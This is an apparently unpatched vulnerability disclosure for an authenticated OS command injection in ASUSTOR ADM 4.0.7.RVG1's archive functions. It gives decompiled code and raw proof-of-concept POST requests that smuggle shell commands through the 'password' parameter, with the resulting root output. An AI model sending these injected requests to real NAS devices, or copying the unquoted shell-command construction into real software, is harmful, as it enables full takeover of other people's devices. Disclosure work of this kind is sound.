# [CVE-TBD] ASUSTOR AS6404T ADM 4.0.7.RVG1 OS Command Injection in Compression Functions (CWE-78)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS6404T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in ASUSTOR ADM 4.0.7.RVG1 (x64 firmware image X64_G3_4.0.7.RVG1.img, affecting all x64 models including AS6404T). The archive helper library /usr/lib/libapp.so.0.0 builds shell command lines for the file explorer's compression feature by concatenating the user-supplied archive password into the command text without quoting: File_Explorer_Compression_List() builds "/usr/builtin/bin/7z -p<PASSWORD> l -slt \"<archive>\" > <tmp>" and File_Explorer_Del_Compression_File() builds "/usr/builtin/bin/zip ... -p<PASSWORD> ..." (with archive entry names merely wrapped in double quotes), and both execute the result through As_System(), whose escaping helper only backslash-escapes the backtick and the dollar sign. A semicolon, double quote, pipe or ampersand in the password therefore breaks out and executes an arbitrary command. The entry points are POST /portal/apis/fileExplorer/fileExplorer.cgi with act=compression_list (parameters src_file, file, sortway, dirway, password) and act=del_compression_list (parameters src_file, total, file, password), reachable by any authenticated NAS user; no administrator membership is required. Verified end-to-end on the original firmware binaries rehosted natively on x86-64: POSTing act=compression_list with password=x;/usr/bin/id > /tmp/inj_id; against an existing zip archive executed the injected command, which wrote "uid=0(root) gid=0(root) euid=999(admin) ..." to /tmp/inj_id (the CGI's real uid is 0; the helper only lowers the effective uid before executing, so the injected command can restore full root privileges at will). A benign password value returns the normal archive listing. This yields arbitrary command execution for any authenticated user, with root real-uid context. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The ADM file explorer's archive listing and archive-entry deletion features shell out to
`7z`/`zip` through command strings built with `snprintf`/`strcat`. The archive password
received from the web request is concatenated into the command line **without any quoting**,
and archive entry names are wrapped only in plain double quotes. The commands are executed
with `As_System()` (libgeneral.so.0.0), whose injection-prevention helper
(`Try_Escaping_Characters_To_Avoid_Command_Injection`) escapes only the backtick and the
dollar sign, leaving `;`, `"`, `|`, `&` and newlines intact. Any authenticated user can
therefore inject shell commands through the `password` parameter of the archive listing
(`act=compression_list`) or archive entry deletion (`act=del_compression_list`) requests.

### Affected Product

- Vendor: ASUSTOR
- Product: AS6404T and all x64 ADM models supported by the G3 image (as31xx/32xx/50xx/51xx/
  52xx/53xx/61xx/62xx/63xx/64xx/65xx/66xx/67xx/70xx/71xx series)
- Firmware: ADM **4.0.7.RVG1** (build 2024-07-16), image `X64_G3_4.0.7.RVG1.img`,
  SHA-256 `13bba13419d77e2002ffba275156d8d01d928f0589f98ab77fd797fe58edce3c`
- Component: `/usr/lib/libapp.so.0.0`, functions `File_Explorer_Compression_List` (0x6a220)
  and `File_Explorer_Del_Compression_File` (0x63cd0); entry CGI
  `/usr/builtin/webman/portal/apis/fileExplorer/fileExplorer.cgi`
- Web front end: lighttpd 1.4.58; the CGI process starts as root
  (`server.username = "root"` in lighttpd.conf)
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: OS command injection (**CWE-78**)
- Entry points:
  - `POST /portal/apis/fileExplorer/fileExplorer.cgi`, `act=compression_list`, with
    `path`, `src_file` (existing archive), `file`, `sortway`, `dirway` and the malicious
    `password`
  - `POST /portal/apis/fileExplorer/fileExplorer.cgi`, `act=del_compression_list`, with
    `path`, `src_file`, `total`, `file` (entries separated by `///`) and the malicious
    `password`; entry names containing `"` additionally break the quoted segments
- Authentication: `O_CGI_AGENT::Revive_Session(agent, 0)` - any valid NAS session, no
  administrator membership required
- Vulnerable code (reproduced from the decompiled binary):

```c
/* fileExplorer.cgi, act=compression_list handler (sub_416120) */
v8 = O_CGI_AGENT::Get_Param(this, "password");
if ( v8 ) Copy_String(v8, (char **)&ptr);      /* ptr -> op.password */
...
File_Explorer_Compression_List(uid_type, user, op, &infos, &n, &total);

/* libapp.so.0.0, File_Explorer_Compression_List (0x6a220) */
v29 = op->password;                            /* default "-1" -> safe constant */
__snprintf_chk(v15, v126, 1, -1, "%s %s%s %s \"%s\" > %s",
    "/usr/builtin/bin/7z", "-p", v29,          /* <-- password, UNQUOTED */
    "l -slt", archive_path, tmp_path);
...
v33 = As_System(v15);                          /* 0x6a903 */
```

```c
/* libapp.so.0.0, File_Explorer_Del_Compression_File (0x63cd0) */
strcpy(v14 + 24, op->password);                /* right after "-p", UNQUOTED */
strcat(v14, "\""); strcat(v14, src); strcat(v14, "\"");
... for each entry: strcat(v13, " \""); strcat(v13, entry); strcat(v13, "\""); ...
As_System(v13);                                /* 0x64375 / 0x644a3 */
```

```c
/* libgeneral.so.0.0, As_System -> Try_Escaping_Characters_To_Avoid_Command_Injection */
if ( strchr("`$", v6) && (v7 & 1) == 0 )
  ++v4;      /* backslash inserted before ` and $ ONLY */
```

Semicolons, double quotes, pipes, ampersands and newlines pass through untouched, so a
password such as `x;/usr/bin/id >/tmp/inj_id;` terminates the `7z` argument and runs the
injected command in the same shell line.

### Authentication Requirements and Attack Conditions

- A valid session for any NAS account (administrator membership not required).
- Network access to the ADM HTTP/HTTPS port.
- An existing archive (zip/7z) inside a share the account can read - the normal object
  this feature operates on; no server-side preconfiguration beyond that.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`. Executed against the original firmware
binaries rehosted natively on x86-64 Linux (lighttpd 1.4.58 from the same image), with a
regular zip archive `/share_test/test.zip` containing `entry1.txt`:

1. Obtain a session for any account (`POST /portal/apis/login.cgi?act=login`).

2. Control request with a benign password:

```
POST /portal/apis/fileExplorer/fileExplorer.cgi
Content-Type: application/x-www-form-urlencoded

sid=<sid>&act=compression_list&path=/share_test&src_file=test.zip&file=/&sortway=Name&dirway=asc&password=abc
```
→ `{ "success": true, ..., "datas": [ { "filename": "entry1.txt", ... } ] }` (clean listing)

3. Injected request:

```
POST /portal/apis/fileExplorer/fileExplorer.cgi
Content-Type: application/x-www-form-urlencoded

sid=<sid>&act=compression_list&path=/share_test&src_file=test.zip&file=/&sortway=Name&dirway=asc&password=x;/usr/bin/id > /tmp/inj_id;
```

### Observed Results and Evidence

Native rehosted environment, original binaries:

```
$ cat /tmp/inj_id
uid=0(root) gid=0(root) euid=999(admin) egid=999(administrators) groups=100(users),999(administrators)
```

- The injected `/usr/bin/id` executed and wrote its output inside the NAS filesystem.
- The helper only lowers the **effective** uid before running the command; the **real** uid
  remains 0, so the injected process can call `setuid(0)` and restore full root privileges.
- With `password=x;/bin/touch /tmp/pwn3;` the marker file `/tmp/pwn3` is created and the
  7-Zip usage banner leaks into the HTTP response (the first command segment `7z -px`
  prints its banner), which independently confirms the shell interpreted the semicolons.
- Benign passwords (`abc`, or omitting `password`) produce the normal archive listing with
  no marker files and no banner.

### Security Impact

Any authenticated NAS user - including unprivileged accounts - executes arbitrary commands
on the NAS operating system with real-uid 0 context. This breaks the intended separation
between the web portal and the OS: the attacker can read or modify all volumes and shares,
tamper with configuration and scheduled tasks, and fully compromise the device.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

- ASUSTOR advisory index AS-2021-001 through AS-2026-025 reviewed; AS-2026-020
  (CVE-2026-67248) is an authenticated stack-based buffer overflow in File Explorer -
  a different flaw class in a different code path. No advisory covers the compression
  command construction.
- CVE-2026-6644 (AS-2026-006) is command injection in the PPTP VPN client - a different
  component.
- The public music.cgi command-injection disclosure (Full Disclosure, October 2026) and
  the sibling report AS1004T-F1 (cifsdrive.cgi `test_connect`) document the same underlying
  `As_System`/`As_Popen` escaping weakness in *other* components (music transcode paths and
  the CIFS drive connection flow). This report documents a distinct vulnerable component
  (archive compression functions in libapp.so.0.0) with different entry points, library
  functions and command lines (`7z`/`zip`). It is submitted as a component-specific
  vulnerability; if the assigning CNA considers all instances one root cause, this report
  should be merged with those disclosures and not assigned a separate identifier.

### Suggested Remediation

- Replace the shell command strings with `fork`/`execv` and an argument vector
  (`nice`, `7z`, `-p<password>`, ... as separate argv entries), as the sibling
  `File_Explorer_Compress_File` function already does.
- Never interpolate request parameters into shell command lines; pass secrets through
  argv or environment instead.
- Replace `As_System`/`As_Popen` with argument-vector execution across the management
  portal.

### Disclosure Status

- Vendor notification: not yet sent for this report.
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
